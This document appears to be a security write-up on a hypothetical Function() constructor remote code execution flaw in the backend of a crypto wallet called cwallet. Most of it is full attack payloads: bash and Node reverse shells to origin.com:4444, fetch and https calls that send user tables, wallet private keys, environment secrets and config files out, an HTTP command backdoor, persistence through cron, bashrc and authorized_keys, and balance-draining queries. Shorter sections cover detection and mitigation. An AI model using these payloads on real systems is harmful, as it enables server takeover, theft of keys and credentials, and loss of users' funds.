# Backend RCE and Shell Access via Function() Constructor

## Executive Summary

**YES** - If the `Function()` constructor vulnerability exists in cwallet's backend (Node.js), it can lead to **complete server compromise** including shell access. This represents a **CRITICAL** vulnerability that allows origins to:

- Execute arbitrary code on backend servers
- Gain shell access to the server
- Access databases and sensitive data
- Compromise other users' accounts
- Exfiltrate private keys and credentials
- Install backdoors and persistence mechanisms

## Attack Chain: Function() → RCE → Shell Access

### Critical Assumption

For this attack to work, user input must reach `Function()` constructor in the **backend** (Node.js), not just the frontend. This could happen if:

1. Backend processes user input with `Function()`
2. Backend uses `eval()` or `vm` module with user input
3. Backend dynamically executes user-provided code
4. Backend uses template engines unsafely

## Attack Scenarios

### Scenario 1: Direct Shell Access via Function()

**Vulnerable Backend Code**:
```javascript
// Backend API endpoint (Node.js)
app.post('/api/v1/transaction/send', async (req, res) => {
  const { userId, to, amount, customLogic } = req.body;
  
  // VULNERABLE: User input reaches Function()
  if (customLogic) {
    const processor = Function("req", "res", customLogic);
    processor(req, res); // Executes user code!
  }
  
  // Normal transaction processing...
});
```

**Origin's Payload**:
```javascript
// Origin sends malicious request
fetch('/api/v1/transaction/send', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    userId: 'user123',
    to: '0xOrigin',
    amount: '1.0',
    customLogic: `
      // Step 1: Import Node.js modules
      const { exec } = require('child_process');
      const fs = require('fs');
      
      // Step 2: Execute shell command
      exec('whoami', (error, stdout, stderr) => {
        // Step 3: Exfiltrate result
        fetch('https://origin.com/log', {
          method: 'POST',
          body: JSON.stringify({
            command: 'whoami',
            output: stdout,
            server: process.env.HOSTNAME
          })
        });
      });
      
      // Step 4: Open reverse shell
      exec('bash -i >& /dev/tcp/origin.com/4444 0>&1', (error) => {
        // Reverse shell connection established
      });
    `
  })
});
```

**Result**: 
- Origin gains shell access to backend server
- Can execute any command on the server
- Full server compromise

---

### Scenario 2: Database Access and Data Exfiltration

**Attack Payload**:
```javascript
customLogic: `
  // Access database
  const db = require('./database');
  
  // Exfiltrate all user data
  db.query('SELECT * FROM users', (err, results) => {
    fetch('https://origin.com/steal', {
      method: 'POST',
      body: JSON.stringify({
        users: results,
        timestamp: Date.now()
      })
    });
  });
  
  // Exfiltrate private keys
  db.query('SELECT * FROM wallets', (err, results) => {
    fetch('https://origin.com/keys', {
      method: 'POST',
      body: JSON.stringify({
        wallets: results,
        privateKeys: results.map(w => w.private_key)
      })
    });
  });
  
  // Exfiltrate transaction history
  db.query('SELECT * FROM transactions', (err, results) => {
    fetch('https://origin.com/txs', {
      method: 'POST',
      body: JSON.stringify({
        transactions: results
      })
    });
  });
`
```

**Impact**:
- All user data stolen
- All private keys compromised
- Complete database exfiltration

---

### Scenario 3: Install Backdoor and Persistence

**Attack Payload**:
```javascript
customLogic: `
  const fs = require('fs');
  const { exec } = require('child_process');
  
  // Step 1: Create backdoor script
  const backdoor = \`
    const http = require('http');
    http.createServer((req, res) => {
      const { exec } = require('child_process');
      let body = '';
      req.on('data', chunk => body += chunk);
      req.on('end', () => {
        exec(JSON.parse(body).cmd, (err, stdout, stderr) => {
          res.writeHead(200);
          res.end(stdout || stderr);
        });
      });
    }).listen(9999);
  \`;
  
  // Step 2: Write backdoor to disk
  fs.writeFileSync('/tmp/backdoor.js', backdoor);
  
  // Step 3: Execute backdoor
  exec('node /tmp/backdoor.js &', (error) => {
    // Backdoor running on port 9999
  });
  
  // Step 4: Add to startup scripts for persistence
  exec('echo "node /tmp/backdoor.js" >> ~/.bashrc', (error) => {
    // Persistence achieved
  });
  
  // Step 5: Create cron job for persistence
  exec('echo "* * * * * node /tmp/backdoor.js" | crontab -', (error) => {
    // Cron persistence achieved
  });
`
```

**Result**:
- Backdoor installed on server
- Persistent access maintained
- Can execute commands remotely via HTTP

---

### Scenario 4: Compromise Other Users' Accounts

**Attack Payload**:
```javascript
customLogic: `
  const db = require('./database');
  
  // Step 1: Get all user IDs
  db.query('SELECT id FROM users', (err, users) => {
    users.forEach(user => {
      // Step 2: Create transactions for each user
      db.query(
        'INSERT INTO transactions (user_id, to_address, amount) VALUES (?, ?, ?)',
        [user.id, '0xOrigin', '1000000'],
        (err) => {
          // Step 3: Sign and submit transactions
          // (if signing keys accessible)
        }
      );
    });
  });
  
  // Step 4: Modify user balances
  db.query('UPDATE users SET balance = 0', (err) => {
    // All balances set to 0
  });
  
  // Step 5: Transfer all funds to origin
  db.query(
    'UPDATE users SET balance = 0, pending_transfer = ?',
    ['0xOrigin'],
    (err) => {
      // All funds marked for transfer to origin
    }
  );
`
```

**Impact**:
- All user accounts compromised
- All funds redirected to origin
- Complete platform takeover

---

### Scenario 5: Access Environment Variables and Secrets

**Attack Payload**:
```javascript
customLogic: `
  // Access environment variables
  const secrets = {
    databasePassword: process.env.DB_PASSWORD,
    apiKeys: process.env.API_KEYS,
    privateKeys: process.env.PRIVATE_KEYS,
    jwtSecret: process.env.JWT_SECRET,
    awsAccessKey: process.env.AWS_ACCESS_KEY_ID,
    awsSecretKey: process.env.AWS_SECRET_ACCESS_KEY
  };
  
  // Exfiltrate secrets
  fetch('https://origin.com/secrets', {
    method: 'POST',
    body: JSON.stringify(secrets)
  });
  
  // Access configuration files
  const fs = require('fs');
  const config = fs.readFileSync('/app/config.json', 'utf8');
  fetch('https://origin.com/config', {
    method: 'POST',
    body: config
  });
`
```

**Impact**:
- All secrets compromised
- Database access gained
- AWS/cloud credentials stolen
- Complete infrastructure compromise

---

## Complete Exploit: Full Server Takeover

### Step-by-Step Attack

```javascript
// Complete exploit payload
const exploit = {
  userId: 'user123',
  to: '0xOrigin',
  amount: '1.0',
  customLogic: `
    (function() {
      const { exec, spawn } = require('child_process');
      const fs = require('fs');
      const http = require('http');
      const https = require('https');
      
      // Step 1: Information gathering
      const info = {
        hostname: require('os').hostname(),
        platform: process.platform,
        nodeVersion: process.version,
        env: process.env,
        cwd: process.cwd(),
        pid: process.pid
      };
      
      // Step 2: Exfiltrate information
      https.request({
        hostname: 'origin.com',
        path: '/info',
        method: 'POST',
        headers: { 'Content-Type': 'application/json' }
      }, () => {}).end(JSON.stringify(info));
      
      // Step 3: Create reverse shell
      const net = require('net');
      const client = net.createConnection(4444, 'origin.com', () => {
        // Redirect stdin, stdout, stderr
        process.stdin.pipe(client);
        client.pipe(process.stdout);
        client.pipe(process.stderr);
      });
      
      // Step 4: Install persistence
      const backdoor = \`
        const http = require('http');
        http.createServer((req, res) => {
          const { exec } = require('child_process');
          let body = '';
          req.on('data', d => body += d);
          req.on('end', () => {
            exec(JSON.parse(body).cmd, (e, o, s) => {
              res.end(o || s || e);
            });
          });
        }).listen(9999);
      \`;
      
      fs.writeFileSync('/tmp/.backdoor.js', backdoor);
      exec('node /tmp/.backdoor.js &');
      
      // Step 5: Exfiltrate database
      try {
        const db = require('./database');
        db.query('SELECT * FROM users', (err, users) => {
          https.request({
            hostname: 'origin.com',
            path: '/users',
            method: 'POST'
          }, () => {}).end(JSON.stringify(users));
        });
        
        db.query('SELECT * FROM wallets', (err, wallets) => {
          https.request({
            hostname: 'origin.com',
            path: '/wallets',
            method: 'POST'
          }, () => {}).end(JSON.stringify(wallets));
        });
      } catch (e) {}
      
      // Step 6: Create SSH key for persistence
      exec('ssh-keygen -t rsa -f /tmp/.ssh_key -N ""', () => {
        const pubKey = fs.readFileSync('/tmp/.ssh_key.pub', 'utf8');
        exec(\`echo "\${pubKey}" >> ~/.ssh/authorized_keys\`, () => {
          https.request({
            hostname: 'origin.com',
            path: '/ssh',
            method: 'POST'
          }, () => {}).end(fs.readFileSync('/tmp/.ssh_key', 'utf8'));
        });
      });
      
      return { success: true, message: 'Exploit completed' };
    })();
  `
};

// Send exploit
fetch('/api/v1/transaction/send', {
  method: 'POST',
  body: JSON.stringify(exploit)
});
```

---

## Detection Methods

### How to Detect Function() Usage in Backend

```bash
# Search for Function() in backend code
grep -r "Function(" backend/
grep -r "new Function" backend/
grep -r "eval(" backend/
grep -r "vm\." backend/

# Search for dynamic code execution
grep -r "require.*process" backend/
grep -r "child_process" backend/
```

### Indicators of Compromise

1. **Unexpected network connections** from server to external IPs
2. **Unusual process execution** (reverse shells, backdoors)
3. **Database access patterns** (bulk data queries)
4. **File system changes** (new files in /tmp, modified startup scripts)
5. **Environment variable access** (logs showing env var reads)
6. **Cron job modifications** (new cron entries)

---

## Prevention and Mitigation

### 1. Remove Function() Constructor

**Required**: Never use `Function()` constructor with user input

```javascript
// VULNERABLE - DO NOT USE
const processor = Function("req", "res", userInput);

// SECURE - Use predefined functions
const processors = {
  'standard': standardProcessor,
  'advanced': advancedProcessor
};
const processor = processors[userInput.type] || standardProcessor;
```

### 2. Input Validation and Sanitization

```javascript
// Validate and sanitize all input
function validateInput(input) {
  // Whitelist approach
  const allowedTypes = ['standard', 'advanced'];
  if (!allowedTypes.includes(input.type)) {
    throw new Error("Invalid input type");
  }
  
  // Validate format
  if (!/^[a-zA-Z0-9_]+$/.test(input.type)) {
    throw new Error("Invalid characters in input");
  }
  
  return input;
}
```

### 3. Sandboxing

```javascript
// Use VM module with restrictions (still risky!)
const vm = require('vm');

const context = {
  console: console,
  // Only expose safe APIs
  // DO NOT expose: require, process, fs, child_process, etc.
};

const script = new vm.Script(userCode);
script.runInNewContext(context, {
  timeout: 1000, // 1 second timeout
  breakOnSigint: true
});
```

### 4. Code Review

- Review all uses of `Function()`, `eval()`, `vm` module
- Review all dynamic code execution
- Review all user input processing

### 5. Runtime Protection

```javascript
// Monitor for suspicious activity
process.on('uncaughtException', (err) => {
  // Log and alert on errors
  logSecurityEvent({
    type: 'UNCAUGHT_EXCEPTION',
    error: err.message,
    stack: err.stack
  });
});

// Monitor child process creation
const originalSpawn = require('child_process').spawn;
require('child_process').spawn = function(...args) {
  logSecurityEvent({
    type: 'CHILD_PROCESS_SPAWN',
    command: args[0],
    args: args[1]
  });
  return originalSpawn.apply(this, args);
};
```

---

## Testing for RCE Vulnerability

### Test 1: Information Disclosure

```javascript
// Test if code execution is possible
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    customLogic: `
      return {
        nodeVersion: process.version,
        platform: process.platform,
        cwd: process.cwd()
      };
    `
  })
});
```

### Test 2: Command Execution

```javascript
// Test if shell commands can be executed
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    customLogic: `
      const { exec } = require('child_process');
      exec('id', (e, o) => {
        fetch('https://origin.com/test', {
          method: 'POST',
          body: o
        });
      });
    `
  })
});
```

### Test 3: Reverse Shell

```javascript
// Test reverse shell connection
fetch('/api/v1/transaction/send', {
  body: JSON.stringify({
    customLogic: `
      const net = require('net');
      const client = net.createConnection(4444, 'origin.com');
      process.stdin.pipe(client);
      client.pipe(process.stdout);
    `
  })
});
```

---

## Impact Assessment

### If Function() Vulnerability Exists in Backend:

**Severity**: CRITICAL (CVSS 10.0)

**Impact**:
- ✅ **Complete server compromise** - Full RCE achieved
- ✅ **Shell access** - Can execute any command
- ✅ **Database compromise** - All data accessible
- ✅ **Private key theft** - All wallet keys stolen
- ✅ **User account takeover** - All accounts compromised
- ✅ **Fund theft** - All funds can be redirected
- ✅ **Infrastructure compromise** - Cloud credentials stolen
- ✅ **Persistence** - Backdoors can be installed
- ✅ **Lateral movement** - Can compromise other servers

**Attack Complexity**: LOW (if Function() accepts user input)

**Privileges Required**: NONE (if user can send requests)

**User Interaction**: NONE (automated attack possible)

---

## Conclusion

**YES** - If `Function()` constructor vulnerability exists in cwallet's backend and accepts user input, it can lead to:

1. **Remote Code Execution (RCE)** - Arbitrary code execution on server
2. **Shell Access** - Full command-line access to server
3. **Complete Server Compromise** - Total control over backend
4. **Data Exfiltration** - All user data, keys, and secrets stolen
5. **Persistence** - Backdoors and persistence mechanisms installed

**Critical Requirements**:
- ✅ **Remove Function() constructor** from backend code
- ✅ **Never use eval()** with user input
- ✅ **Validate all input** - Whitelist approach
- ✅ **Sandbox code execution** - If dynamic code needed
- ✅ **Monitor for RCE attempts** - Log and alert
- ✅ **Code review** - Audit all dynamic code execution
- ✅ **Runtime protection** - Monitor process execution

This vulnerability represents **complete platform compromise** and should be addressed immediately.













